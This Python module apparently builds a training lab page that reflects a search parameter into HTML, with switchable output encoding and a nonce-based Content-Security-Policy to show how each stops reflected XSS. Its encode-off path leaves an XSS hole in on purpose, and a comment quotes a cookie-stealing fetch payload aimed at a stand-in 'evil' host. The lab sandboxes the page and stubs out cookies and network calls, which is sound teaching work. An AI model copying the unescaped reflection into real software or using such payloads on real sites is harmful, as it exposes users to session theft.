"""CyberShield Lab & Auditor - Real Reflected XSS vs Output Encoding & CSP Lab.

The server renders a tiny "CyberShield Digital Library" search page and reflects the ``q`` parameter
back into the HTML exactly like a vulnerable web application would. Two independent, REAL defenses
can be switched on:

* Output encoding  -> ``html.escape`` turns ``<script>`` into inert ``&lt;script&gt;`` text.
* Content-Security-Policy -> a genuine CSP response header with a per-response nonce. The browser
  itself refuses to run injected inline scripts / event handlers and fires a real
  ``securitypolicyviolation`` event, which the page forwards to the lab console.

Safety: the frontend loads this page inside ``<iframe sandbox="allow-scripts">`` WITHOUT
``allow-same-origin``. Injected script therefore runs in an opaque origin: it cannot read the
platform's DOM, storage or APIs. ``document.cookie``, ``fetch`` and ``new Image().src`` are replaced
by harmless simulators that only post a message back to the lab console, so the bundled payloads never
send anything over the network.
"""
from __future__ import annotations

import html
import json
import secrets

FAKE_SESSION = "lab_session=4f9c2e7a1b8d6053; role=demo; user=mohammed"
_MAX_Q = 300


def _bool(v) -> bool:
    return str(v).lower() in ("1", "true", "yes", "on")


def render_xss_page(query: str, encode, csp) -> tuple[str, dict]:
    """Return (html_body, extra_headers) for the reflected-search page."""
    q = str(query or "")[:_MAX_Q]
    encode = _bool(encode)
    csp = _bool(csp)
    nonce = secrets.token_urlsafe(16)
    reflected = html.escape(q, quote=True) if encode else q  # <-- the vulnerable line when encode=False

    headers = {
        "Cache-Control": "no-store",
        "X-CyberShield-Lab": f"reflected-xss; encoding={'on' if encode else 'off'}; csp={'on' if csp else 'off'}",
    }
    # ``sandbox allow-scripts`` is ALWAYS sent: it forces this deliberately vulnerable page into an opaque
    # origin even if someone opens it directly, so injected script can never call the platform's own APIs.
    # It does not restrict scripts, so the "CSP off" mode still demonstrates a working XSS.
    isolation = "sandbox allow-scripts; frame-ancestors 'self'"
    if csp:
        headers["Content-Security-Policy"] = (
            f"default-src 'none'; script-src 'nonce-{nonce}'; style-src 'unsafe-inline'; "
            f"img-src data:; base-uri 'none'; form-action 'none'; {isolation}"
        )
    else:
        headers["Content-Security-Policy"] = isolation
    headers["X-Frame-Options"] = "SAMEORIGIN"

    fake_session = json.dumps(FAKE_SESSION)
    # The bootstrap script is trusted (it carries the nonce). It installs safe simulators so that
    # classic payloads like alert(document.cookie) or fetch('//evil/?c='+document.cookie) are
    # *observable* by the lab without ever touching the real browser cookie jar or the network.
    bootstrap = f"""
(function(){{
  var report = function(kind, detail){{ try {{ parent.postMessage({{cs:'xss-lab', kind:kind, detail:String(detail).slice(0,240)}}, '*'); }} catch(e) {{}} }};
  try {{ Object.defineProperty(document, 'cookie', {{ get: function(){{ report('cookie-read', {fake_session}); return {fake_session}; }}, set: function(){{}} }}); }} catch(e) {{}}
  window.alert = function(m){{ report('alert', m); }};
  window.confirm = window.prompt = function(m){{ report('alert', m); return null; }};
  window.fetch = function(u){{ report('exfil', u); return Promise.resolve(new Response('')); }};
  var origImage = window.Image;
  window.Image = function(){{ var img = new origImage(); Object.defineProperty(img, 'src', {{ set: function(v){{ report('exfil', v); }} }}); return img; }};
  document.addEventListener('securitypolicyviolation', function(e){{ report('csp-block', (e.violatedDirective || e.effectiveDirective) + ' -> ' + (e.blockedURI || 'inline')); }});
  window.addEventListener('error', function(e){{ if (e && e.message) report('js-error', e.message); }});
  window.addEventListener('load', function(){{ report('loaded', document.querySelectorAll('script').length); }});
}})();
"""

    body = f"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="utf-8">
<title>CyberShield Digital Library - Search</title>
<script nonce="{nonce}">{bootstrap}</script>
<style>
  body{{margin:0;font:15px/1.6 "Segoe UI",system-ui,Tahoma,sans-serif;background:#f6f7f9;color:#1c2330}}
  header{{background:#123c69;color:#fff;padding:12px 18px;display:flex;justify-content:space-between;align-items:center}}
  header b{{font-size:16px}} header span{{opacity:.8;font-size:12px}}
  main{{padding:16px 18px}}
  .bar{{display:flex;gap:8px;margin-bottom:14px}}
  .bar div{{flex:1;background:#fff;border:1px solid #cfd6e0;border-radius:6px;padding:7px 10px;color:#667085;overflow:hidden;white-space:nowrap;text-overflow:ellipsis}}
  .bar i{{font-style:normal;background:#123c69;color:#fff;border-radius:6px;padding:7px 14px}}
  .res{{background:#fff;border:1px solid #e3e7ee;border-radius:8px;padding:14px}}
  .q{{background:#fff7d6;border-radius:4px;padding:1px 4px}}
  small{{color:#667085}}
</style>
</head>
<body>
<header><b>CyberShield Digital Library</b><span>library.cybershield.local/search</span></header>
<main>
  <div class="bar"><div>{html.escape(q, quote=True) or 'Search books, theses, journals...'}</div><i>Search</i></div>
  <div class="res">
    <p>Search results for: <span class="q">{reflected}</span></p>
    <p><small>0 documents matched your query. Try a different keyword.</small></p>
  </div>
</main>
</body>
</html>"""
    return body, headers
